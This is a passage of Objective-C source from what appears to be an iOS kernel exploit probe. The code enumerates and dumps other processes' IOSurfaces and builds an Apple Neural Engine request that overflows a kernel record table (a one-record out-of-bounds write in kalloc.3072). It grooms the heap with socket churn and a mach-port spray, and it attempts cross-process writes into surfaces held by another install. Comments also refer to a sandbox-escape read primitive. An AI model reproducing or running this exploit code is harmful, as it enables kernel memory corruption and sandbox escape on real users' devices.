                    [out appendString:@"  [v65 GUEST] no stable 0x4000 census candidate — census-hold failed (retry the tap)\n"];
                    p044_write_log(out);
                    return out;
                }
                g_guestHold = held;
                g_guestHoldSid = heldSid;
                g_guestHoldTile = 0; /* aned content, not our tile */
                [out appendFormat:@"\n=== v65 GUEST CENSUS HOLD: sid=%u (aned-class, shared-registry candidate, 0x4000, held via lookup CFRetain) ===\n",
                    heldSid];
                [out appendFormat:@"  backup candidates (if the fire's 3a.5 says NOT RESOLVABLE, retry with one):"];
                int logged = 0;
                for (int k = 0; k < nc && logged < 6; k++)
                    if (cand[k] != heldSid) { [out appendFormat:@" %u", cand[k]]; logged++; }
                [out appendString:@"\n"];
                if (p044_sfLock(g_guestHold, 1, NULL) == 0) {
                    uint8_t *b = (uint8_t *)p044_sfBase(g_guestHold);
                    if (b) {
                        p044_write_bin(@"p044_guest_pre.bin", b, P044_REQ_OUT_BYTES);
                        g_guestPreValid = 1;
                        [out appendFormat:@"  p044_guest_pre.bin written (base u16=0x%02x%02x bytes0..7=%02x %02x %02x %02x %02x %02x %02x %02x)\n",
                            b[1], b[0], b[0], b[1], b[2], b[3], b[4], b[5], b[6], b[7]];
                    }
                    p044_sfUnlock(g_guestHold, 1, NULL);
                }
                [out appendString:@"  KEEP THIS APP BACKGROUND-ALIVE (no force-quit). Push this sid as p044_target.txt into the STANDALONE app's Documents (house_arrest) + p044_fill.txt=<pattern e.g. 5eaf,4b1d,3c2f,2d3e> + p044_req_in.txt=127 + p044_model.txt=XVRC27_127in_copyout, tap the STANDALONE (its 3a.5 line must say sid RESOLVES — aned class), then return and tap with p044_guest.txt again (any content) to OBSERVE: p044_guest_after.bin showing the STANDALONE's chosen pattern at the base = CROSS-PROCESS CHOSEN-CONTENT WRITE into a surface THIS process holds mapped.\n"];
                p044_write_log(out);
                return out;
            } else {
            uint16_t tile = p044FillTileValid ? p044FillTile : 0x4b1d;
            CFTypeRef srf = p044_surface_create_poc(P044_REQ_OUT_BYTES, (uint8_t)(tile & 0xff));
            if (!srf) {
                [out appendString:@"  [v62 GUEST] hold surface create failed\n"];
                p044_write_log(out);
                return out;
            }
            if (p044_sfLock(srf, 0, NULL) == 0) {
                uint8_t *b = (uint8_t *)p044_sfBase(srf);
                size_t n = p044_sfAllocSz(srf);
                if (b && n)
                    for (size_t o = 0; o + 1 < n; o += 2) {
                        b[o] = (uint8_t)(tile & 0xff);
                        b[o + 1] = (uint8_t)(tile >> 8);
                    }
                p044_sfUnlock(srf, 0, NULL);
            }
            g_guestHold = srf;
            g_guestHoldSid = p044_sfGetID ? p044_sfGetID(srf) : 0;
            g_guestHoldTile = tile;
            [out appendFormat:@"\n=== v62 GUEST HOLD: sid=%u tile=0x%04x (LE %02x %02x x8192) ===\n",
                g_guestHoldSid, tile, tile & 0xff, tile >> 8];
            [out appendString:@"  KEEP THIS APP BACKGROUND-ALIVE (no force-quit — the surface dies with the process). Tap p146 in the STANDALONE install NEXT (it reads this sid from the system pasteboard and writes p044_target.txt — no house_arrest needed, v78), tap the STANDALONE P044, then return here and tap p146+p044 again to observe. p044_guest_pre.bin written.\n"];
            /* v78: the sid HANDOFF rides the system pasteboard (the
               Documents/house_arrest channel cannot deliver files between
               installs on this build — 2026-11-01 law). Decimal sid only;
               p146 in the STANDALONE consumes it into p044_target.txt. */
            {
                id pb = ((id (*)(Class, SEL))objc_msgSend)(
                    NSClassFromString(@"UIPasteboard"),
                    NSSelectorFromString(@"generalPasteboard"));
                if (pb)
                    ((void (*)(id, SEL, id))objc_msgSend)(pb,
                        NSSelectorFromString(@"setString:"),
                        [NSString stringWithFormat:@"%u", g_guestHoldSid]);
                [out appendString:@"  [v78] sid also placed on the system pasteboard\n"];
            }
            if (p044_sfLock(srf, 1, NULL) == 0) {
                uint8_t *b = (uint8_t *)p044_sfBase(srf);
                if (b) {
                    p044_write_bin(@"p044_guest_pre.bin", b, P044_REQ_OUT_BYTES);
                    g_guestPreValid = 1;
                }
                p044_sfUnlock(srf, 1, NULL);
            }
            p044_write_log(out);
            return out;
            } /* end plain-hold (v62) branch */
        }
    }

    /* v60 model flag: app Documents/p044_model.txt, one line = the model
       NAME (e.g. XVRC27_254in_passthrough). Consumed on read (one file =
       one deliberate fire). The name must exist as .mlmodelc in the bundle
       and contain no path separator. Default stays addchain. */
    {
        NSString *docs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *flagPath = [docs stringByAppendingPathComponent:@"p044_model.txt"];
        NSString *s = [NSString stringWithContentsOfFile:flagPath
                                                encoding:NSUTF8StringEncoding error:NULL];
        if (s) {
            NSString *name = [[s componentsSeparatedByCharactersInSet:
                [NSCharacterSet newlineCharacterSet]] firstObject];
            name = [name stringByTrimmingCharactersInSet:
                [NSCharacterSet whitespaceAndNewlineCharacterSet]];
            if (name.length && [name rangeOfString:@"/"].location == NSNotFound) {
                NSURL *probe = [[NSBundle mainBundle] URLForResource:name
                                                        withExtension:@"mlmodelc"];
                if (probe) {
                    g_modelNameOverride = [name copy];
                    [out appendFormat:@"  [v60] MODEL OVERRIDE=%@ (from app Documents/p044_model.txt; file consumed)\n", name];
                } else {
                    [out appendFormat:@"  [v60] p044_model.txt: '%@' has no .mlmodelc in bundle — default kept (%@)\n",
                        name, COREML_MODEL_NAME];
                }
            } else {
                [out appendFormat:@"  [v60] p044_model.txt malformed (empty or contains '/') — default kept (%@)\n",
                    COREML_MODEL_NAME];
            }
            unlink(flagPath.fileSystemRepresentation);
        } else {
            /* v60.1: file-absent was SILENT (21:03 run burned a fire on the
               addchain default with no marker line). Loud miss + the exact
               searched path so a wrong/stale container UUID can never
               swallow the override again. ASCII only (em-dash mojibakes
               through the log channel). Log-only, no behavior change. */
            NSString *learnedModel = [LabLearn aneModel];
            if (learnedModel.length) {
                NSURL *probe = [[NSBundle mainBundle] URLForResource:learnedModel
                                                        withExtension:@"mlmodelc"];
                if (probe) {
                    g_modelNameOverride = [learnedModel copy];
                    [out appendFormat:@"  [sku-model] MODEL=%@ (LabLearn/SKU/bandit). 12 mini uses 127-in min; hunt 23F77 keeps 191-in addchain unless the bandit picked small127.\n",
                     learnedModel];
                } else {
                    [out appendFormat:@"  [sku-model] MODEL=%@ not in bundle — compile default kept (%@)\n",
                     learnedModel, COREML_MODEL_NAME];
                }
            } else {
                [out appendFormat:@"  [v61b] MODEL-FLAG MISS: Documents/p044_model.txt not found — default = addchain-191 B1 (in-bounds primitive test; no override needed). Override is OPTIONAL: write ONE bundled .mlmodelc NAME (e.g. XVRC27_254in_passthrough) into this exact path via SSH, force-quit, then tap again:\n    %@\n", flagPath];
            }
        }
    }

    /* v66 copyout-lane GUARDS (pre-fire; the round cannot silently misfire
       or bind a recycled/alias sid):
       1. copyout model selected => req_in FORCED to 127 (the model's fixed
          127-in + 1-out = exactly 128 records = the consumer's ceiling;
          anything else = a misfit request the consumer would reject — or
          worse, a request whose grammar the copyout model does not define).
          Loud, in-tap, honest.
       2. FILL-PATTERN distinctness census printed BEFORE the fire (a
          all-equal list = uniform pattern — the honest note, never silent).
       3. target round-trip/alias = already gated at arm time (v57 SID-ALIAS
          + v62 round-trip BROKEN drops) — nothing new to add there. */
    /* v78 EMBER AUTO-ARM: Documents/p044_ember.txt (any content, consumed)
       = the whole copyout round from ONE file, zero host-side pushes:
       model forced to XVRC27_127in_copyout, req_in forced 127, fill =
       127 in-code distinct tiles (0x4141 + i*0x111), target = census
       auto-pick (pre-creation band). The v77 guards still validate;
       the guest sid (when provided) rides p044_target.txt as before.
       HONESTY (the privileges question): no privilege is minted by this
       mode — the write prong is THIS fire, the read prong is p116's
       sandbox-escape (read-only); both run inside the free set. */
    {
        NSString *efDocs = NSSearchPathForDirectoriesInDomains(
            NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
        NSString *efPath = [efDocs stringByAppendingPathComponent:@"p044_ember.txt"];
        if ([[NSFileManager defaultManager] fileExistsAtPath:efPath]) {
            unlink(efPath.fileSystemRepresentation);
            g_modelNameOverride  = @"XVRC27_127in_copyout";
            p044ReqInOverride    = 127u;
            for (int i = 0; i < 127; i++)
                p044FillPattern[i] = (uint16_t)(0x4141 + i * 0x111);
            p044FillPatternCount = 127;
            p044FillTileValid    = 1;
            p044FillTile         = p044FillPattern[0];
            [out appendString:@"  [v78] EMBER AUTO-ARM: copyout + 127 + 127-code-tiles armed IN-CODE; "
                              @"zero host files; census auto-pick; the v77 guards ride unchanged\n"];
            [out appendString:@"  [v78] privileges honesty: read prong = p116 escape (read-only), "
                              @"write prong = this fire; no privilege minted beyond the free set\n"];
        }
    }
    {
        NSString *mn = p044_model_name();
        if ([mn rangeOfString:@"copyout"].location != NSNotFound) {
            uint32_t ri = p044_req_in();
            if (ri != 127u) {
                [out appendFormat:@"  [v77] COPYOUT GUARD: req_in=%u != 127 for %@ - FORCED to 127 (the model's grammar; the misfit request would be a silent misfire)\n",
                    ri, mn];
                p044ReqInOverride = 127u;
            } else {
                [out appendString:@"  [v77] COPYOUT GUARD: req_in=127 matches the copyout grammar\n"];
            }
            {
                int dupecnt = 0, seenIdx = 0;
                uint16_t seen[127];
                memset(seen, 0, sizeof seen);
                for (int i = 0; i < p044FillPatternCount && i < 127; i++) {
                    int was = 0;
                    for (int k = 0; k < seenIdx; k++)
                        if (seen[k] == p044FillPattern[i]) { was = 1; break; }
                    if (was) dupecnt++;
                    else if (seenIdx < 127) seen[seenIdx++] = p044FillPattern[i];
                }
                [out appendFormat:@"  [v77] FILL PATTERN distinct: %d distinct / %d slots (dup=%d)\n",
                    seenIdx, p044FillPatternCount, dupecnt];
                if (p044FillPatternCount >= 2 && dupecnt == 0)
                    [out appendString:@"  [v77] FILL distinct full: chosen per-slot pattern armed\n"];
                else if (p044FillPatternCount <= 1)
                    [out appendString:@"  [v77] FILL single/uniform tile: chosen UNIFORM output; the multi-byte lane off\n"];
                else
                    [out appendString:@"  [v77] FILL duplicates present: the written pattern still matches tile-by-tile\n"];
            }
        }
    }

    NSString *stop = [LabDeviceProfile stopUnlessA14_23F77:@"p044"];
    if (stop) { [out appendString:stop]; p044_write_log(out); return out; }
    [out appendString:[LabDeviceProfile identBlock]];
    [out appendString:[LabDeviceProfile huntTapWarn:@"p044"]];
    [LabDeviceProfile stampLastTap:@"p044"];
    {
        const LabOffTab *off = LabOff();
        uint32_t recs = p044_req_in() + 1u;
        if (off && off->ane_fill_cap && recs >= 0x80u) {
            [out appendFormat:@"EXPECT-BAD %s fill_cap=1. N=%u records=%u >= 0x80 -> 0xe00002c2 on this SKU. Probe still fires.\n",
             off->tag ? off->tag : "?", p044_req_in(), recs];
        } else if (off && off->ane_table_size && off->ane_table_size != 0x820u) {
            uint32_t cap = LabAneInBoundsRecords(off);
            [out appendFormat:@"EXPECT-BAD %s ane_table_size=0x%x rec_off=0x%x in-bounds=%u (T8150 MapAlloc, not A14 0x820). Probe still fires.\n",
             off->tag ? off->tag : "?", off->ane_table_size, off->ane_record_off, cap];
            [out appendFormat:@"  T8150 geometry: records at +0x%x, table_size=0x%x, in-bounds=%u. N+1=%u => OOB=%u. Do not remaining-fire past in-bounds this TAP.\n",
             off->ane_record_off, off->ane_table_size, cap, recs, recs > cap ? recs - cap : 0u];
        } else if (!off) {
            [out appendString:@"EXPECT-BAD LabOff NULL (iPhone18,1/18,3 unknown). Probe still fires.\n"];
        }
    }
    p044_write_log(out);

    // 1. Find model (v61b: addchain-191 B1 = MIL-DIR lane FIRST. The bundle
    //    ships model/ (model.mil/options.plist/weights1.bin) and NO
    //    XVRC27_191in_1out_addchain.mlmodelc — v61 ran findCoreMLModelURL
    //    here and dead-ended ("No .mlmodelc or .mlmodel in bundle") before
    //    the ANE fire ever armed. Non-addchain (override) keeps the lane.)
    NSURL *modelURL = nil; /* MLModel A source; nil on the MIL lane */
    if (p044_model_is_addchain()) {
        NSURL *milPhase1 = [self findMilModelURL:out];
        if (!milPhase1) {
            [out appendString:@"  STOP: addchain-191 B1 needs the bundled model/ MIL dir (no 191in .mlmodelc exists)\n"];
            p044_write_log(out); return out;
        }
        [out appendString:@"  [v61b] MIL-dir lane: model A = on-device ANECCompile (PHASE 3b); "
                          "CoreML predict lane (coreml-fallback) unavailable this boot — predOK is NOT the oracle, the ANE fire is\n"];
    } else {
        modelURL = [self findCoreMLModelURL:out];
        if (!modelURL) { p044_write_log(out); return out; }
    }

    // 1b. model-name guard (log only, no abort)
    if (p044_model_is_addchain()) {
        [out appendFormat:@"  MODEL-NOTE: addchain model confirmed ('%@')\n", p044_model_name()];
    } else {
        [out appendFormat:@"  MODEL-NOTE: model '%@' (non-addchain) — verdict FLAG re-based: with the OUTPUT-SID lane armed, prediction FAIL is expected (the result, if any, went to the FOREIGN output); prediction OK with foreign diff=0 means the OUTPUT record did NOT steer (lane failed silently)\n",
            p044_model_name()];
    }
    p044_write_log(out);

    // 2. Load model A (the OOB fire) — skipped on the MIL lane (model stays nil)
    MLModel *model = nil;
    if (modelURL) {
        model = [self loadCoreMLModel:modelURL out:out];
        if (!model) { p044_write_log(out); return out; }
    }

    // 2b. v71: do NOT CoreML-load B. MLModel load + predict caches the
    //     127inmin program (note 120 yBc t=0.00s). Direct B load is PHASE 3b.5.
    MLModel *modelB = nil;
    [out appendString:@"  [v71] CoreML B load SKIPPED (cache poison). Direct B = first evaluate of 127inmin.\n"];
    p044_write_log(out);

    // 3a. IOSurface dlsym (request surfaces need create/getid/base/lock)
    [out appendString:@"\n=== PHASE 3a: IOSurface dlsym ===\n"];
    if (!p044_surface_syms(out)) {
        [out appendString:@"  STOP: IOSurface dlsym unavailable\n"];
        p044_write_log(out);
        return out;
    }
    p044_write_log(out);

    // 3a.5 (v53) FOREIGN-SID CENSUS + OUT-SID TARGET SELECT — runs BEFORE the
    //   request build so g_foreignOutSid is set when p044_ane_build_request
    //   binds the output. (v52 bug, runs 2-3: census sat after the build —
    //   the lane never armed and the out-entry stayed our own output sid.)
    //   Pre-creation: we have not made any surfaces yet, so EVERY hit here is
    //   genuinely foreign. The first hit becomes the OUTPUT-SID LANE target;
    //   its content (64B) + use count are snapshotted pre-fire (read-only
    //   lock, kIOSurfaceLockReadOnly=1 — no writes, no sync).
    //   MemoryMapRequest_gated consumer: resolves sid -> IOSurface from the
    //   ENTRY ARRAY, validates plane/size vs the model's expected buffer size,
    //   validates symbol index vs the model's counts. Foreign 0x4000 surfaces
    //   pass all three for A's OUTPUT slot (383 hits, all 16384 B — v51 runs).
    [out appendString:@"\n=== PHASE 3a.5: foreign-sid census + OUT-SID TARGET SELECT (IOSurfaceLookup 1..1200, no size filter; pre-creation) ===\n"];
    if (p044_sfLookup) {
        uint32_t ourSids[1024]; size_t nOur = 0;
        for (uint32_t k = 0; k < g_nSurf && nOur < 1024u; k++)
            if (g_surfs[k]) ourSids[nOur++] = p044_sfGetID(g_surfs[k]);
        /* v62: a held guest surface is OURS too — never a census target
           (the guest's own fire must not write its own held surface and
           fake the cross-process oracle). */
        if (g_guestHold && g_guestHoldSid && nOur < 1024u)
            ourSids[nOur++] = g_guestHoldSid;
        uint32_t forFirst[8]; size_t nFirst = 0;
        int foreignHits = 0, lookNull = 0, censusDumps = 0;
        /* v78: per-class counts + a sid map for cross-install diffing */
        int clsCount[4] = {0, 0, 0, 0};
        NSMutableString *sidMap = [NSMutableString stringWithString:
            @"sid\talloc\tformat\twidth\theight\tbytesPerRow\tuseCount\tclass\n"];
        for (uint32_t sid = 1; sid <= 1200; sid++) {
            CFTypeRef f = p044_sfLookup(sid);
            if (!f) { lookNull++; continue; }
            BOOL ours = NO;
            for (size_t k = 0; k < nOur && !ours; k++)
                if (ourSids[k] == sid) ours = YES;
            if (!ours) {
                foreignHits++;
                size_t sz = p044_sfAllocSz ? p044_sfAllocSz(f) : 0;
                int cls = p044_sid_class(sid, f);
                if (cls >= 0 && cls <= 3) clsCount[cls]++;
                p044_sid_desc d; p044_sid_desc_of(f, &d);
                uint32_t ucm = p044_sfUseCount ? p044_sfUseCount(f) : 0;
                [sidMap appendFormat:@"%u\t%u\t%c%c%c%c\t%u\t%u\t%u\t%u\t%@\n",
                    sid, d.size,
                    (d.fmt >> 24) & 0xff, (d.fmt >> 16) & 0xff, (d.fmt >> 8) & 0xff, d.fmt & 0xff,
                    d.w, d.h, d.bpr, ucm, p044_cls_name(cls)];
                /* v62 ROUND-TRIP probe: does lookup(arg)->GetID return the
                   arg? The 128-fire saw census arg 310 resolve to a surface
                   reported as GetID 312535552 — if the id spaces really
                   differ, the file-target lane must trust GetID(f), not the
                   arg. Logged for every 0x4000 hit (bounded). */
                uint32_t rt = p044_sfGetID ? p044_sfGetID(f) : 0;
                [out appendFormat:@"  [for] sid=%u size=%zu rt=%u%s\n", sid, sz, rt,
                    rt == sid ? "" : "  <<< ROUND-TRIP BROKEN"];
                /* v62 FORENSICS: full-content dump of every 0x4000-sized
                   foreign hit (cap 12 files ≈ 192 KB) to Documents/
                   p044_census_<sid>.bin — pulled via house_arrest and used to
                   classify ownership (our 0x41..0x50 staging fills vs system
                   content). Read-only lock, no sync, no writes to the surface. */
                if (sz == P044_REQ_OUT_BYTES && censusDumps < 12) {
                    if (p044_sfLock(f, 1, NULL) == 0) {
                        uint8_t *b = (uint8_t *)p044_sfBase(f);
                        if (b) {
                            NSString *nm = [NSString stringWithFormat:@"p044_census_%u.bin", sid];
                            p044_write_bin(nm, b, sz);
                            censusDumps++;
                        }
                        p044_sfUnlock(f, 1, NULL);
                    }
                }
                /* v61d: stillness candidates restricted to 0x4000-sized hits.
                   The Oct-16 17:25 tap wasted the pick on sid=18 (131072 B
                   staging, first hit, stable) and v57 then dropped it at
                   PHASE 3c — the 16:57 EMBERFORGE re-test never armed. Only
                   0x4000-sized targets can pass the v57 size gate, so only
                   they are worth the 1.2 s stillness window. */
                /* v78: only pre-existing surfaces are candidates */
                if (sz == P044_REQ_OUT_BYTES && cls == 2 && nFirst < 8) forFirst[nFirst++] = sid;
            }
            P044_RELEASE(f);
        }
        [out appendFormat:@"  census: lookup-null=%d not-staged=%d ours=%zu\n",
            lookNull, foreignHits, nOur];
        {
            NSString *mp = [[p044_docs_dir() stringByAppendingPathComponent:@"p044_sid_map.txt"] copy];
            [sidMap writeToFile:mp atomically:YES encoding:NSUTF8StringEncoding error:nil];
        }
        [out appendFormat:@"  [v78] classes: ours=%d after-birth=%d pre-existing=%d recycled-id=%d "
                          @"(birth census %@). Map -> Documents/p044_sid_map.txt. "
                          @"Only pre-existing + in use + non-zero is claimable as foreign.\n",
            clsCount[0], clsCount[1], clsCount[2], clsCount[3],
            g_birthDone ? @"taken at process start" : @"NOT taken — nothing is claimable"];
        /* v56 STILLNESS CHECK (note 126 §3): a target that mutates on its own
           (Siri VAD / our own CoreML staging surfaces — the census "foreign"
           band is most likely our OWN staging, not cross-process) poisons the
           pre/post diff. The 6f "cross-process write signal" was exactly this
           false positive. Pick the first candidate byte-stable across a
           1.2 s read-only re-diff; movers are skipped (excludes live
           writers). Read-only lock (kIOSurfaceLockReadOnly=1) — no writes. */
        /* v78: file override and census picks go through the same gate. */
        if (p044TargetSidOverride) {
            [out appendFormat:@"  [v62] OUT-SID TARGET=%u (file override — guest loop)\n",
                p044TargetSidOverride];
            p044_check_target(p044TargetSidOverride, YES, out);
        }
        for (size_t k = 0; k < nFirst && g_foreignOutSid == 0; k++)
            p044_check_target(forFirst[k], NO, out);
        if (g_foreignOutSid) {
            [out appendFormat:@"  [v78] OUT-SID TARGET=%u useCount=%u kind=%@\n",
                g_foreignOutSid, g_foreignUsePre,
                g_targetKind == 1 ? @"guest-proven (magic tile present)"
                                  : @"foreign (present before this process, in use, non-zero, stable)"];
        } else if (nFirst > 0 || p044TargetSidOverride) {
            [out appendString:@"  [v78] no target passed the gate — lane NOT armed this tap\n"];
        }
        /* v64: in the guest ANE-hold tap the OUTPUT surface must be OUR OWN
           so cleanup can hold it — the request OUTPUT must NOT bind to a
           census target. Discard the stillness pick (census itself stays
           for forensics; the pick is what arms the lane at build time). */
        if (g_guestHoldANE && g_foreignOutSid) {
            [out appendFormat:@"  [v64] guest ANE-hold tap: census pick sid=%u DISCARDED — lane intentionally NOT armed so the request OUTPUT surface is our own (held at cleanup)\n",
                g_foreignOutSid];
            g_foreignOutSid = 0;
            g_foreignSnapValid = 0;
        }
        if (foreignHits > 0) {
            [out appendString:@"  *** Surfaces this probe did not create resolve by id. That alone "
                              "is not cross-process proof (v56): the class line above says how many "
                              "existed before this process started. ***\n"];
            [out appendString:@"  first foreign sids:"];
            for (size_t k = 0; k < nFirst; k++) [out appendFormat:@" %u", forFirst[k]];
            [out appendString:@"\n"];
        } else {
            [out appendString:@"  [ ] lookup task-scoped (no foreign hits) — cross-process "
                              @"needs the clobber/consume lane as planned\n"];
        }
    } else {
        [out appendString:@"  [!] IOSurfaceLookup dlsym failed — census skipped\n"];
    }
    p044_write_log(out);

    // 3b. _ANEModel/_ANEClient load — evaluate must run on the SAME
    //     sharedConnection (run#1: fresh conn -> sel0 kr=0x5, sel2 0xe00002c2)
    [out appendString:@"\n=== PHASE 3b: _ANEModel/_ANEClient load (sharedConnection) ===\n"];
    NSURL *milURL = [self findMilModelURL:out];
    /* v61b: on the MIL lane modelURL is nil — keep the v56 lane-fix alive by
       falling back to the bundled 254in addchain .mlmodelc as TRANSPORT ONLY
       (MIL handle==0 retries the mlmodelc URL so the direct lane still arms).
       It is NOT model A; the request stays p044_req_in() inputs from OUR
       surfaces. */
    NSURL *transportFallback = modelURL ?: [[NSBundle mainBundle]
        URLForResource:@"XVRC27_254in_1out_addchain" withExtension:@"mlmodelc"];
    p044_ane_load_model(milURL ?: modelURL, transportFallback, out);
    p044_write_log(out);

    // 3c. Build _ANERequest — 191 input surfaces = OUR sids, BEFORE the spray
    [out appendFormat:@"\n=== PHASE 3c: build _ANERequest (%ux0x4000 inputs + 1x0x4000 output, sids -> forge set) ===\n", p044_req_in()];
    g_aneReqOk = p044_ane_build_request(out);
    if (!g_aneReqOk) {
        [out appendString:@"  [!] request not built — fire falls back to CoreML 191 predict (ids[] neutered)\n"];
    }
    p044_write_log(out);

    [out appendString:@"\n=== PHASE 3b.5: Direct B (one-app second client OR skip) ===\n"];
    g_aneBClient = p044_try_second_client(out);
    if (g_aneBClient) {
        [out appendString:@"  [v72] DISTINCT _ANEClient — loading Direct B on it (one-app overlap attempt)\n"];
        g_aneBOk = p044_ane_load_b(out);
        if (g_aneBOk) g_aneBReqOk = p044_ane_build_request_b(out);
    } else {
        [out appendString:@"  [v72] in-process Direct B SKIPPED. Guest: Documents/p044_guest.txt=directB then tap P044; this install fires A only.\n"];
        g_aneBOk = 0;
        g_aneBReqOk = 0;
    }
    if (g_aneBClient && (!g_aneBOk || !g_aneBReqOk)) {
        [out appendString:@"  [v72] second-client Direct B NOT armed — A still fires\n"];
    }
    p044_write_log(out);

    // 3. Create features
    MLDictionaryFeatureProvider *provider = [self createFeatures:out];
    if (!provider) { p044_write_log(out); return out; }
    MLDictionaryFeatureProvider *providerB = nil; /* v71: CoreML B unused */
    (void)modelB; (void)providerB;

    [out appendString:@"\n=== PHASE 3e: CoreML B baseline SKIPPED ===\n"];
    [out appendString:@"  [v71] first Direct B evaluate is PHASE 4g/5b (consume-forge). CoreML predict would cache 127inmin.\n"];
    p044_write_log(out);

    // 4. Start heap churn BEFORE spray
    [out appendString:@"\n=== PHASE 4c: heap churn seed (LuminaKRW effect) ===\n"];
    struct rlimit rl = { 0x10000, 0x10000 };
    setrlimit(RLIMIT_NOFILE, &rl);
    g_churn_go = 1;
    pthread_t churnTid;
    pthread_create(&churnTid, NULL, churn_worker, NULL);
    [NSThread sleepForTimeInterval:CHURN_SETTLE_SEC];
    [out appendFormat:@"  churn running (%d-socket create/close loop)\n", CHURN_BATCH];
    p044_write_log(out);

    // 5. Spray
    mach_port_t *drain = NULL;
    pair_t *pairs = [self sprayOut:out drain:&drain];
    if (!pairs || !drain) {
        [out appendString:@"  STOP: Spray failed\n"];
        g_churn_go = 0;
        pthread_join(churnTid, NULL);
        p044_write_log(out);
        return out;
    }
    p044_write_log(out);

    // 5b. NEON witnesses after spray, before fire
    [out appendFormat:@"\n=== PHASE 4d: NEON witnesses (%d threads, V0..V31 magic) ===\n",
        NEON_WITNESS_COUNT];
    [self startWitnesses:out];
    p044_write_log(out);

    [out appendString:@"\n=== PHASE 4e: NEON control scan (pre-fire, expect all-match) ===\n"];
    p044_slot_audit(out, "pre-fire");
    [self neon_scan:out tag:@"control-pre-fire"];
    p044_write_log(out);

#if P044_CONTROL_RECV
    [out appendString:@"\n=== PHASE 4f: control recv (one port-kind victim, pre-fire) ===\n"];
    [self controlRecv:pairs out:out];
    p044_write_log(out);
#else
    [out appendString:@"\n=== PHASE 4f: control recv DISABLED (P044_CONTROL_RECV=0) ===\n"];
    p044_write_log(out);
#endif

    // 4g. v71 CONSUME-FORGE: Direct B evaluate starts ~1ms before A's OOB fire.
    [out appendString:@"\n=== PHASE 4g: Direct B concurrent evaluate (t-1ms; consume-forge window) ===\n"];
    NSMutableString *bBuf = [NSMutableString string];
    __block double yBcLocal = NAN;
    dispatch_semaphore_t bDone = dispatch_semaphore_create(0);
    if (g_aneBOk && g_aneBReqOk) {
        dispatch_async(dispatch_get_global_queue(QOS_CLASS_USER_INITIATED, 0), ^{
            NSDate *t0 = [NSDate date];
            g_aneBFireRc = p044_ane_client_fire_b(bBuf);
            g_aneBFireT = -[t0 timeIntervalSinceNow];
            dispatch_semaphore_signal(bDone);
        });
        usleep(1000);
        [out appendString:@"  [v71] Direct B launched t-1ms. 128-record table is allocated in CheckandPrewire then MemoryMapped. A's 1-record OOB (table+0xC00) aims at B.record[0] if the two 3072s are adjacent. CoreML B is not used.\n"];
        [out appendString:@"  Signals: B t>0 (not cache), B err (geometry), B outSid useCount, or A's {outSid,0,1,2} recvd in a sprayed extra.\n"];
    } else {
        dispatch_semaphore_signal(bDone);
        [out appendString:@"  [v71] Direct B not armed — A fires alone (16B neighbor is a live kmsg if adjacent).\n"];
    }
    p044_write_log(out);

    // 6. FIRE — v48.1 G1/G2: _ANEClient doEvaluateDirectWithModel, ids[] = OUR request surfaces
    [out appendFormat:@"\n=== PHASE 5: FIRE — _ANEClient doEvaluateDirectWithModel (%u request surfaces) ===\n", p044_req_in()];
    {
        uint32_t nIn = p044_req_in();
        uint32_t nRec = nIn + 1u; /* +1 output; CheckandPrewire concatenates */
        const LabOffTab *capOff = LabOff();
        uint32_t cap = LabAneInBoundsRecords(capOff);
        if (!cap) cap = 192u;
        uint32_t spill = (nRec > cap) ? (nRec - cap) : 0u;
        [out appendFormat:@">>> ids[] = OUR staged sids, inputs 0..%u + 1 output -> %u records vs capacity %u; OOB records=%u <<<\n",
            nIn ? nIn - 1u : 0u, nRec, cap, spill];
        if (capOff && capOff->ane_table_size && capOff->ane_table_size != 0x820u) {
            [out appendFormat:@">>> T8150 CheckandPrewire: records at +0x%x, alloc 0x%x, in-bounds=%u (LabOff %s). <<<\n",
             capOff->ane_record_off, capOff->ane_table_size, cap,
             capOff->tag ? capOff->tag : "?"];
        } else {
            [out appendString:@">>> CheckandPrewire: capacity 192, NO bound check, 16B stride INLINE in kalloc.3072 <<<\n"];
        }
        if (spill == 0) {
            [out appendFormat:@">>> in-bounds (N+1 <= %u): panic NOT expected — if it panics anyway, the ips IS evidence <<<\n\n", cap];
        } else if (spill == 1) {
            [out appendFormat:@">>> 1-record OOB (N=%u): first 16B at neighbor+0. Mapped neighbor = silent 16B store. HOLE_MODE=0 keeps kmsgs LIVE. <<<\n\n", nIn];
        } else {
            [out appendFormat:@">>> %u-record OOB vs cap %u. Panic possible. <<<\n\n", spill, cap];
        }
    }
    p044_write_log(out);

    NSString *fireMode = @"not-attempted";
    int fireRc = -1;
    BOOL predOK = NO;

    /* v61c: re-snapshot the lane target IMMEDIATELY pre-fire. The arm-time
       snapshot (PHASE 3c) predates B's baseline/concurrent predicts and the
       spray — anything writing the target band in that gap pollutes the 6f
       diff (the 16:57 EMBERFORGE candidate: 2 B at offset 0 = 0x000060ca
       could have been our own B/CoreML staging, not the request path — the
       arm snapshot was taken BEFORE B's baseline predict ran). Re-validate
       (alias + size) and re-snap here so the 6f oracle measures only the
       fire window. B concurrent stays t-1ms by design (consume-forge). */
    if (g_foreignOutSid != 0 && p044_sfLookup) {
        CFTypeRef fPre = p044_sfLookup(g_foreignOutSid);
        if (!fPre) {
            [out appendFormat:@"  [v61c] PRE-FIRE: sid %u no longer resolves — lane dropped\n",
                g_foreignOutSid];
            g_foreignOutSid = 0;
        } else {
            BOOL oursPre = NO;
            uint32_t fPreSid = p044_sfGetID ? p044_sfGetID(fPre) : 0;
            for (uint32_t k = 0; k < g_nSurf && !oursPre; k++)
                if (g_surfSids[k] && g_surfSids[k] == fPreSid) oursPre = YES;
            size_t fszPre = p044_sfAllocSz ? p044_sfAllocSz(fPre) : 0;
            if (oursPre || (fszPre != 0 && fszPre != P044_REQ_OUT_BYTES)) {
                [out appendFormat:@"  [v61c] PRE-FIRE: sid %u aliased/size %zu — lane dropped\n",
                    g_foreignOutSid, fszPre];
                P044_RELEASE(fPre);
                g_foreignOutSid = 0;
            } else {
                if (p044_sfLock(fPre, 1, NULL) == 0) {
                    uint8_t *bPre = (uint8_t *)p044_sfBase(fPre);
                    if (bPre) { memcpy(g_foreignSnap, bPre, sizeof(g_foreignSnap)); g_foreignSnapValid = 1; }
                    p044_sfUnlock(fPre, 1, NULL);
                }
                g_foreignUsePre = p044_sfUseCount ? p044_sfUseCount(fPre) : 0;
                P044_RELEASE(fPre);
                [out appendFormat:@"  [v61c] PRE-FIRE SNAPSHOT REFRESHED: sid=%u useCount=%u\n",
